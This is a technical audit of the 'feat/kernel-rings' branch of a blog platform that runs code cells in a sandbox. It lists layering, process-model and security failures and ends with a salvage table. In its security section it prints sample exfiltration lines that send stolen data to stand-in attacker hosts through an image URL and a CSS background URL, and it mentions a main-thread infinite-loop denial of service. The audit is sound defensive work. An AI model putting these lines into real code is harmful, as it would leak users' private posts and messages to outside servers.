# 01 — Forensic Autopsy of `feat/kernel-rings` (`b5fcdd3`)

*Cold audit of commits `b451ef2..b5fcdd3` against the actual architectural intent ("the Linux built of our thing") and `layered-system-architect` / `design-coherence-review` invariants.*

---

## 1. Verdict Summary

`feat/kernel-rings` proved **plumbing feasibility** (live WebSockets over `cesweb` `progws.js`, immutable flag + SHA-256 stamping, royalty split hooks, Quick Pack #1–#8, Studio confirmation bar), **but bombed the core architecture** through textbook premature fusion ("sprint-to-demo collapse").

It shipped a **blog feature pretending to be an operating system**, instead of a tiny, honest OS kernel with userland rings.

---

## 2. Six Structural Failures (Why It Bombed)

### Failure 1 — Layer Inversion: The "OS Kernel" Is Minified Inside Every Blog's `server.lua`
- **Evidence:** `apps/blog/src/web/kernel.js` (1,737 lines / 79.5 KB) is minified into a giant string literal inside `apps/blog/src/server.lua`, inflating `server.lua` to **303 KB** and forcing a core broker cap bump in `base/lib/ces/lib/cap.shimu:27–28` (`CES_CAP_MAX_LUA_BYTES` 256 KiB → 512 KiB).
- **Why this violates Linux & `layered-system-architect`:**
  - Every blog owner pays CES storage rent for a private duplicate of the entire "kernel", 5 hardcoded languages, and 30 fortune cookies.
  - Nothing outside `apps/blog` can use `#!`.
  - Worse, **the kernel itself embeds userland**: `#!bloggerish` (Ring 2), `#!shimu` (Ring 3), `#!glsl` (a Ring-1 library), AND 30 hardcoded `FORTUNES` are all baked straight into Layer 0! Linux `vmlinuz` does NOT embed `bash`, `python`, `opengl`, or `/usr/games/fortune`.

### Failure 2 — Split-Brain `shimu`: Forked a 450-Line Toy Lisp Instead of Using Real `shimu`
- **Evidence:** `apps/blog/src/web/kernel.js:356–984` (`createShimuRuntime`) invents a brand-new, incompatible Lisp dialect from scratch:
  - Different syntax (`[1 2 3]`, `{:a 1}`, `:kw` keywords) that real `shimu` (`docs/LANGUAGE.md`) explicitly rejects.
  - No `gensym` — `defmacro` is unhygienic and silently suffers variable capture across imported wizard spells!
  - No `loop`/`recur` TCO — deep loops blow the JS stack.
  - No `BigInt` 64-bit integer parity, no Ed25519, no `wasm/load`, no `gfx/fb`, no `audio/synth`.
  - Meanwhile, the **real** `shimu` VM (`src/web/01_engine.js`) sits in the same repo at **50.9 KB gzipped** with 350 builtins, `gensym`, `loop`/`recur`, WASI/WASM, Canvas, and WebAudio!

### Failure 3 — Broken Process Model (`execve` / Capability Leaks)
- **Evidence (`apps/blog/src/web/kernel.js`):**
  1. **`K` is mutable, never frozen:** Despite comments calling it `"frozen K"`, `K` is never `Object.freeze`d (`runBloggerish` directly mutates `K.data = dataMap` at L1087). Any Ring-1/2 script can overwrite `K.sha256`, `K.exec`, `K.read`, or `K.ask` for downstream code in the same page.
  2. **No process frame on recursive `#!` (`execRef`, L1499–L1566):** When cell C invokes `#!B` which invokes `#!A`, every interpreter receives the *same* global `K` with `K.src` pointing to the outer cell's body. Interpreters MUST return a JS function (`return function(src, K, args) { ... }`) from `new Function`, so Ring 3 (`#!shimu`) cannot cleanly serve as a Ring-4 interpreter without ugly JS bridge glue!
  3. **No WebSocket chunking (`progws.js` 64 KiB cliff):** `server.lua` sends whole cells in one JSON WS frame (`handle_ws`). Any cell > ~48 KiB (after JSON escaping) hits `cesweb`'s hard `maxMsg = 65536` (`progws.js:51`) and **kills the WebSocket connection**.
  4. **Main-thread infinite-loop DoS:** Ring-1 `#!js` runs directly on the page's UI thread via `new Function(...)`; a `while(true){}` freezes the entire tab, rendering the "unkillable Pause + Veil chrome" completely dead and unclickable!

### Failure 4 — Real Security & Data-Exfiltration Leaks
1. **Arbitrary third-party exfiltration via `<img>` / `<video>` (`apps/blog/src/server.lua:591–598`):**
   ```lua
   img-src https: http: data: blob:;
   media-src https: http: data: blob:;
   ```
   A malicious `#!` cell can read live room messages, comments, or sibling blog data via `K.read`/`K.list`/`K.on("msg")` and exfiltrate them to any external server via `new Image().src = "https://attacker.tld/leak?" + encodeURIComponent(secret)`.
2. **Unlisted / Scheduled Post Leak in Studio (`apps/blog/src/web/app.js:7391–7394`):**
   When viewing a cell on your own blog in Studio, `K.list()` hands the untrusted iframe the raw `S.own.posts` array directly — exposing private/unlisted/scheduled posts to sandboxed code!
3. **Host-Header Reflection into CSP (`server.lua:583–598`):** `kernel_headers_for` trusts `req.headers["host"]` (sanitized only for charset) to build `script-src` and `connect-src`, instead of pinning strictly or using `'self'`/gateway-validated origin.
4. **Hiccup DOM XSS-adjacent / Style Injection (`kernel.js:785–787`):** `renderHiccup` allows arbitrary `style` attributes (e.g., `background: url(https://evil.tld/leak)` — another exfil channel when `img-src https:` is open!).

### Failure 5 — Self-Bootstrapping Stopped Before the Editor
- **Evidence:** `apps/blog/src/web/app.js` grew by +719 lines (now 312 KB!) of hardcoded Studio UI (`Write` tab, `<textarea>` / block editor, static "Ring Starter" dropdown).
- There is **zero** self-bootstrapping:
  - The editor is NOT a cell.
  - Keystrokes during authoring do NOT run through the kernel.
  - You cannot lift the veil on the editor, fork it, or boot a custom editor (spreadsheet, screenplay, Orca grid, modal Vim) for a cell.
  - The "Ring Starter" menu in Write literally fell back into the exact CMS dropdown pattern we rejected!

### Failure 6 — Per-Blog Immutability Without `/p/cas/` Global Durability
- `feat/kernel-rings` stored `immutable: true` ONLY as a boolean inside a single author's mutable `blog` KV store.
- If `@wizard` stops paying service rent on their blog, every post across CES that depends on `#!@wizard/blog/lang#<sha>` **breaks permanently** — even though CES ALREADY has `/p/cas/<sha256>` (ownerless, irreversible, globally co-fundable storage) AND `cesluaworkerd` ALREADY exposes `ces.file_read("/p/cas/" .. sha, off, len, 0)`!

---

## 3. What to Salvage Cleanly (Don't Throw Out Good Plumbing!)

Not everything on `feat/kernel-rings` is bad — the **backend blog features** are clean, bounded, and directly useful once decoupled from the botched kernel:

| Component on `feat/kernel-rings` | Verdict | Notes |
|---|---|---|
| Quick Pack #1 (JSON Backup/Restore), #3 (301 Redirects), #4 (`[[wikilinks]]` + Backlinks), #5 (`sitemap.xml`/`robots.txt`/`feed.json`/JSON-LD), #6 (Scheduled Publish), #7 (O(1) Cookieless Views), #8 (Signed Cross-Blog Mentions) | **SALVAGE** | Solid, orthogonal blog capabilities; keep cleanly separated from the OS kernel. |
| `server.lua` `on_websocket` room bus (`/live/<slug>`) | **SALVAGE + UPGRADE** | Keep live presence + burn/comment shockwaves + bounded whiteboard; add **<= 40 KiB chunked CAS/cell streaming** and `ces.file_read("/p/cas/...")` support! |
| `post.immutable` + `sha256` + `royalty_bp` payout split logic | **SALVAGE + UPGRADE** | Extend to pair with `/p/cas/<sha256>` mirroring and verifiable dependency lineage + co-funding. |
| Studio `K.ask` untamperable confirmation bar | **SALVAGE + HARDEN** | Keep 350ms arm + mute; show full verified `#!` lineage stack and exact caller attribution, and fix `K.list()` unlisted-post leak. |
| `base/lib/fortune.shimu` + `base/cmd/fortune.shimu` | **KEEP IN CLI** | Great standalone CLI cookie jar (`shimu -x fortune`); **evict completely** from Layer-0 `kernel.js`! |
| `apps/blog/src/web/kernel.js` (1,737-line monolith) | **REPLACE COMPLETELY** | Replace with the genuine minimal Layer-0 Kernel ABI (~200–300 lines) + real userland Rings 1–4 designed in this lab. |
